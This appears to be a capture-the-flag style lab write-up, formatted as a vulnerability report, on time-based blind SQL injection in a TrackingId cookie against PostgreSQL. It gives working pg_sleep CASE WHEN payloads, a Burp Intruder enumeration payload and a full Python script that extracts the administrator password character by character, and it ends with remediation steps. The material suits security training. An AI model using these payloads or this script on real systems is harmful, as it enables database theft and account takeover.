# Blind SQL Injection (Time-Based) with Data Exfiltration in `TrackingId` Cookie

## Summary
A time-based blind SQL injection vulnerability exists in the `TrackingId` session cookie on the `/filter` endpoint (`GET /filter?category=Gifts`). Because the application suppresses database error messages and returns identical `HTTP/2 200 OK` responses regardless of query results, user-supplied input in `TrackingId` is concatenated directly into a backend PostgreSQL query. By injecting conditional `CASE WHEN ... THEN pg_sleep(...)` subqueries, an unauthenticated attacker can infer boolean conditions from server response latency, enumerate password length, exfiltrate the `administrator` account password (`ljd2vz9n2ersdcfvf42m`), and achieve full administrative account takeover.

* **Vulnerability Class:** SQL Injection (Time-Based Blind Data Exfiltration)
* **CWE:** CWE-89 (Improper Neutralization of Special Elements used in an SQL Command)
* **OWASP Top 10:** A03:2021 – Injection
* **Affected Endpoint:** `GET /filter?category=Gifts`
* **Affected Parameter:** `Cookie: TrackingId`
* **Original Tracking ID:** `EXRPi5q9D2wHTpAf`
* **Backend Database:** PostgreSQL
* **Extracted Credentials:** `administrator : ljd2vz9n2ersdcfvf42m`

---

## Steps to Reproduce

1. **Confirm Time-Based Blind SQL Injection & PostgreSQL Backend:**
   Capture `GET /filter?category=Gifts` in Burp Proxy, send it to **Repeater**, and inject a 10-second PostgreSQL sleep payload into the `TrackingId` cookie:

   ```http
   GET /filter?category=Gifts HTTP/2
   Host: 0a030021041ad6c4801b6ca900b700fd.web-security-academy.net
   Cookie: TrackingId=EXRPi5q9D2wHTpAf' || pg_sleep(10)--; session=7IF05L5pG3r8UR8Ez7FJR70CoQPHcq2m

The server pauses for 10,196 milliseconds before returning HTTP/2 200 OK (5,586 bytes), confirming PostgreSQL execution.


1. Verify Conditional CASE WHEN Latency Execution:
Test a conditional CASE WHEN expression to confirm that execution delays can be triggered selectively based on boolean conditions:
```
EXRPi5q9D2wHTpAf' || (select case when (1=1) then pg_sleep(10) else pg_sleep(-1) end)--
```
Because 1=1 evaluates to true, the server delays response delivery for 10,289 milliseconds.


2. Confirm users Table and administrator Account Existence:
Query the users table to verify that an administrator record exists:
```
EXRPi5q9D2wHTpAf' || (select case when (username='administrator') then pg_sleep(10) else pg_sleep(-1) end from users)--
```
The server responds after 10,235 milliseconds, confirming both the users table and the administrator username.


3. Enumerate Password Length via Burp Intruder:
Send the request to Burp Intruder (Sniper attack) using a 2-second sleep threshold (pg_sleep(2)) to optimize speed, and test integer lengths 1–30 with LENGTH(password)>§1§:
```
EXRPi5q9D2wHTpAf' || (select case when (username='administrator' and LENGTH(password)>§1§) then pg_sleep(2) else pg_sleep(-1) end from users)--
```
Payloads 1 through 19 trigger ~2,200 ms delays (2,220 ms at 19), whereas payload 20 (LENGTH(password)>20) returns immediately in 362 ms, confirming an exact password length of 20 characters.


4. Extract Administrator Password via Python Automation (sqli-lab-15.py):
Using a custom Python script iterating through positions 1–20 across lowercase alphanumeric characters (a-z, 0-9) with SUBSTRING(password, pos, 1) and a 5-second sleep threshold (THRESHOLD = 4.5), extract the complete password character by character:
```
import requests, time, string

URL = "[https://0a030021041ad6c4801b6ca900b700fd.web-security-academy.net/](https://0a030021041ad6c4801b6ca900b700fd.web-security-academy.net/)"
BASE_TRACKING = "EXRPi5q9D2wHTpAf"
SESSION = "7IF05L5pG3r8UR8Ez7FJR70CoQPHcq2m"
SLEEP_SEC = 5
THRESHOLD = 4.5
CHARSET = string.ascii_lowercase + string.digits

password = ""
for pos in range(1, 21):
    for ch in CHARSET:
        payload = f"{BASE_TRACKING}' || (SELECT CASE WHEN (username='administrator' AND SUBSTRING(password,{pos},1)='{ch}') THEN pg_sleep({SLEEP_SEC}) ELSE pg_sleep(-1) END FROM users)--"
        start = time.time()
        requests.get(URL, cookies={"TrackingId": payload, "session": SESSION})
        if time.time() - start >= THRESHOLD:
            password += ch
            print(f"[+] Position {pos}: '{ch}' -> {password}")
            break
print(f"\n[✓] Administrator password: {password}")
```
The script recovers the full 20-character password: ljd2vz9n2ersdcfvf42m.


5. Authenticate as administrator:
Navigate to /login and sign in using administrator and ljd2vz9n2ersdcfvf42m to gain administrative access and solve the lab.


## Expected vs. Actual Behavior
| Expected Behavior: The TrackingId cookie should be bound as a parameterized query parameter so SQL keywords, subqueries, and timing functions (CASE WHEN, pg_sleep()) cannot alter database execution.

| Actual Behavior: Arbitrary SQL subqueries injected into TrackingId execute directly on PostgreSQL, enabling an attacker to exfiltrate sensitive database records character by character through response timing differences.


## Proof of Concept (Screenshots)
1. Time-Based Blind SQLi Confirmation (10,196 ms Delay)
 ![Time-Based Blind SQLi Confirmation](../screenshots/sqli-15-time-delay-confirm.png)
2. Conditional CASE WHEN (1=1) Latency Verification (10,289 ms Delay)
![Conditional CASE WHEN Test](../screenshots/sqli-15-case-when-test.png)
3. administrator Account Confirmation in users Table (10,235 ms Delay)
![Administrator Account Confirmation](../screenshots/sqli-15-admin-check.png)
4. Password Length Enumeration in Burp Intruder (20 Characters)
![Password Length Enumeration](../screenshots/sqli-15-intruder-length.png)
5. Automated Password Exfiltration via Python (ljd2vz9n2ersdcfvf42m)
![Python Password Extraction](../screenshots/sqli-15-python-extraction.png)
6. Lab 15 Solved (Authenticated as administrator)
![Lab 15 Solved](../screenshots/sqli-15-solved.png)


## Impact
An unauthenticated remote attacker can exploit this vulnerability to extract arbitrary database contents—including administrative credentials, password hashes, session tokens, and customer PII—resulting in complete administrative compromise of the application and unauthorized access to backend data.

## Remediation
Use Parameterized Queries (Prepared Statements): Bind the TrackingId cookie value as a typed parameter rather than concatenating raw cookie strings into SQL queries.

Restrict Database Privileges & Query Execution: Apply the principle of least privilege to the application's database user and enforce strict query timeouts to limit data exfiltration via timing side channels.

